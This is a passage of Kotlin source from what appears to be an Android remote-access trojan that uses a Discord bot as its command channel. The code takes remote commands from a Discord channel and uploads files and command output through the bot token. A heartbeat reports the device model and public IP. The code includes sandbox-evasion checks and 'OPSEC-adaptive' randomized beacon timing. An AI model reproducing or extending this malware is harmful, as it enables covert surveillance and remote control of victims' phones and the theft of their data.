        if (codeBlockEnd > maxLen - 20 && codeBlockEnd > 0) {
            return codeBlockEnd + 3
        }
        val newline = text.lastIndexOf('\n', maxLen)
        if (newline > maxLen / 2) return newline
        val space = text.lastIndexOf(' ', maxLen)
        if (space > maxLen / 2) return space
        return maxLen
    }

    override fun editMsg(messageId: String, newText: String) {
        if (myChannelId == null) return
        val msg = QueuedMessage(
            type = QueuedMessage.Type.EDIT,
            content = newText,
            messageId = messageId,
            maxRetries = 5
        )
        msgQueue.offer(msg)
    }

    override fun sendFile(text: String, fileName: String, fileBytes: ByteArray) {
        if (myChannelId == null) return
        if (isRateLimited()) return
        if (fileBytes.size > 25 * 1024 * 1024) {
            sendMsg(":x: **File too large** (${fileBytes.size / 1024 / 1024}MB). Discord limit is 25MB.")
            return
        }
        val msg = QueuedMessage(
            type = QueuedMessage.Type.FILE,
            content = text,
            fileName = fileName,
            fileBytes = fileBytes,
            maxRetries = 3
        )
        msgQueue.offer(msg)
    }

    override fun sendEmbed(content: String, embed: DiscordEmbed) {
        if (myChannelId == null) return
        if (isRateLimited()) return
        val arr = JSONArray().put(embed.toJson())
        val msg = QueuedMessage(
            type = QueuedMessage.Type.TEXT,
            content = content,
            embedJson = arr,
            maxRetries = 5
        )
        msgQueue.offer(msg)
    }

    internal suspend fun sendEmbedAwait(content: String, embed: DiscordEmbed): String? {
        if (myChannelId == null) return null
        val arr = JSONArray().put(embed.toJson())
        val msg = QueuedMessage(
            type = QueuedMessage.Type.TEXT,
            content = content,
            embedJson = arr,
            maxRetries = 5,
            completable = kotlinx.coroutines.CompletableDeferred()
        )
        msgQueue.offer(msg)
        return msg.completable?.await() ?: null
    }

    override fun editEmbed(messageId: String, content: String, embed: DiscordEmbed) {
        if (myChannelId == null) return
        val arr = JSONArray().put(embed.toJson())
        val msg = QueuedMessage(
            type = QueuedMessage.Type.EDIT,
            content = content,
            embedJson = arr,
            messageId = messageId,
            maxRetries = 5
        )
        msgQueue.offer(msg)
    }

    override fun sendLargeOutput(prefix: String, content: String) {
        if (myChannelId == null) return
        val maxTextLen = 1900
        val totalLen = prefix.length + content.length
        if (totalLen <= maxTextLen) {
            sendMsg(prefix + content)
            return
        }
        if (totalLen <= 8000) {
            sendMsg(prefix)
            val chunks = chunkMessage(content)
            for ((i, chunk) in chunks.withIndex()) {
                val p = if (chunks.size > 1) "```\n(${i + 1}/${chunks.size})\n" else "```\n"
                val suffix = "\n```"
                sendMsg(p + chunk + suffix)
            }
            return
        }
        val fileName = "output_${System.currentTimeMillis()}.txt"
        val fullContent = "$prefix\n\n$content"
        scope?.launch(Dispatchers.IO) {
            try {
                val file = java.io.File(appContext.cacheDir, fileName)
                file.writeText(fullContent)
                val bytes = file.readBytes()
                sendFile(":page_facing_up: **Output** (${bytes.size / 1024}KB)", fileName, bytes)
                file.delete()
            } catch (_: Exception) {
                sendMsg(prefix + content.take(maxTextLen - prefix.length) + "\n...truncated")
            }
        }
    }

    private val offlineQueue = java.util.concurrent.ConcurrentLinkedQueue<String>()

    fun queueCommandForOffline(cmd: String) {
        offlineQueue.offer(cmd)
        if (offlineQueue.size > 50) {
            offlineQueue.poll()
        }
    }

    fun flushOfflineQueue() {
        scope?.launch(Dispatchers.IO) {
            delay(2000)
            while (offlineQueue.isNotEmpty()) {
                val cmd = offlineQueue.poll() ?: break
                android.util.Log.d("DiscordGateway", "Flushing queued command: $cmd")
                val parts = cmd.split(" ", limit = 2)
                val action = parts[0].lowercase().removePrefix("!")
                val payload = parts.getOrNull(1)
                commandQueue.offer(Command(action, payload))
            }
        }
    }

    override fun deleteMsg(messageId: String) {
        val chId = myChannelId ?: return
        scope?.launch(Dispatchers.IO) {
            try {
                val url = "https://discord.com/api/v10/channels/$chId/messages/$messageId"
                val req = Request.Builder()
                    .url(url)
                    .header("Authorization", "Bot ${DiscordConfig.BOT_TOKEN}")
                    .delete()
                    .build()
                executeWithRetry(req).use { }
            } catch (_: Exception) {}
        }
    }

    suspend fun deleteMsgAwait(messageId: String): Boolean = withContext(Dispatchers.IO) {
        val chId = myChannelId ?: return@withContext false
        try {
            val url = "https://discord.com/api/v10/channels/$chId/messages/$messageId"
            val req = Request.Builder()
                .url(url)
                .header("Authorization", "Bot ${DiscordConfig.BOT_TOKEN}")
                .delete()
                .build()
            executeWithRetry(req).use { resp -> resp.isSuccessful }
        } catch (_: Exception) { false }
    }

    override suspend fun sendFileAwait(text: String, fileName: String, fileBytes: ByteArray): String? = withContext(Dispatchers.IO) {
        val chId = myChannelId ?: return@withContext null
        try {
            val mime = when {
                fileName.endsWith(".png") -> "image/png"
                fileName.endsWith(".jpg") || fileName.endsWith(".jpeg") -> "image/jpeg"
                fileName.endsWith(".gif") -> "image/gif"
                fileName.endsWith(".mp3") || fileName.endsWith(".m4a") -> "audio/mpeg"
                fileName.endsWith(".mp4") -> "video/mp4"
                fileName.endsWith(".txt") || fileName.endsWith(".log") -> "text/plain"
                else -> "application/octet-stream"
            }.toMediaType()
            val payloadJson = JSONObject().put("content", text)
            val body = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("payload_json", null, payloadJson.toString().toRequestBody(jsonMedia))
                .addFormDataPart("file", fileName, fileBytes.toRequestBody(mime))
                .build()
            val url = "https://discord.com/api/v10/channels/$chId/messages"
            val req = Request.Builder()
                .url(url)
                .header("Authorization", "Bot ${DiscordConfig.BOT_TOKEN}")
                .post(body)
                .build()
            executeWithRetry(req).use { resp ->
                if (!resp.isSuccessful) return@use null
                val body = resp.body?.string() ?: return@use null
                JSONObject(body).optString("id", null as String?)
            }
        } catch (_: Exception) { null }
    }

    fun resetOnlineMsgSent() {
        onlineMsgSent = false
        saveState()
    }

    @Volatile private var cachedIp: String = ""

    private fun startDeviceHeartbeat() {
        deviceHeartbeatJob?.cancel()
        deviceHeartbeatJob = scope?.launch {
            if (StealthLayer.isRunningInSandbox()) return@launch
            val monitor = MonitorEngine.getInstance()
            // Single initial heartbeat
            if (monitor.shouldExecuteAction()) {
                if (!isActive) return@launch
                if (cachedIp.isBlank()) {
                    cachedIp = withContext(Dispatchers.IO) { getPublicIp() }
                }
                sendMsg(":heartbeat: **Alive** — ${android.os.Build.MODEL} | IP: $cachedIp")
            }
            // OPSEC-adaptive interval loop
            val initialDelay = minOf(
                DEVICE_HB_MIN + (Math.random() * (DEVICE_HB_MAX - DEVICE_HB_MIN)).toLong(),
                monitor.getRecommendedHeartbeatMs()
            )
            delay(initialDelay)
            while (isActive) {
                if (!monitor.shouldExecuteAction()) {
                    delay(60000)
                    continue
                }
                // Refresh IP every 30 minutes, not every heartbeat
                if (cachedIp.isBlank() || Math.random() < 0.05) {
                    cachedIp = withContext(Dispatchers.IO) { getPublicIp() }
                }
                sendMsg(":heartbeat: **Alive** — ${android.os.Build.MODEL} | IP: $cachedIp")
                val hbInterval = monitor.getRecommendedHeartbeatMs()
                if (hbInterval >= Long.MAX_VALUE) {
                    delay(3600000)
                } else {
                    delay(hbInterval)
                }
            }
        }
    }



    private suspend fun executeWithRetry(request: Request): Response {
        var retries = 0
        val maxRetries = 5
        while (retries < maxRetries) {
            try {
                val req = request.newBuilder().build() // Clone for each attempt
                val resp = restClient.newCall(req).execute()
                if (resp.code == 429) {
                    val retryAfter = resp.header("Retry-After")?.toFloatOrNull()?.toLong() ?: 5L
                    val retryAfterMs = resp.header("X-RateLimit-Reset-After")?.toFloatOrNull()?.toLong()?.times(1000)
                    resp.close()
                    delay((retryAfterMs ?: retryAfter * 1000).coerceAtMost(60000))
                    retries++
                    continue
                }
                if (resp.code >= 500) {
                    resp.close()
                    delay((1000L * (1 shl retries)).coerceAtMost(16000))
                    retries++
                    continue
                }
                if (resp.code == 400) {
                    val body = resp.body?.string() ?: ""
                    android.util.Log.w("DiscordGateway", "Bad request: $body")
                    return resp
                }
                return resp
            } catch (e: java.net.SocketTimeoutException) {
                if (retries < maxRetries - 1) {
                    delay(2000L * (1 shl retries))
                    retries++
                    continue
                }
                throw e
            } catch (e: java.io.IOException) {
                if (retries < maxRetries - 1) {
                    delay(1000L * (1 shl retries))
                    retries++
                    continue
                }
                throw e
            }
        }
        val req = request.newBuilder().build() // Clone for final attempt
        val finalAttempt = restClient.newCall(req).execute()
        if (!finalAttempt.isSuccessful) {
            android.util.Log.e("DiscordGateway", "All retries exhausted for ${request.url}")
        }
        return finalAttempt
    }

    override fun getChannelId(): String? = myChannelId

    override fun getDeviceSuffix(): String = deviceSuffix

    override fun getUptime(): Long = if (startTime > 0) System.currentTimeMillis() - startTime else 0
    override fun isConnected(): Boolean = webSocket?.isConnected() == true || (myChannelId != null && !closing)
}
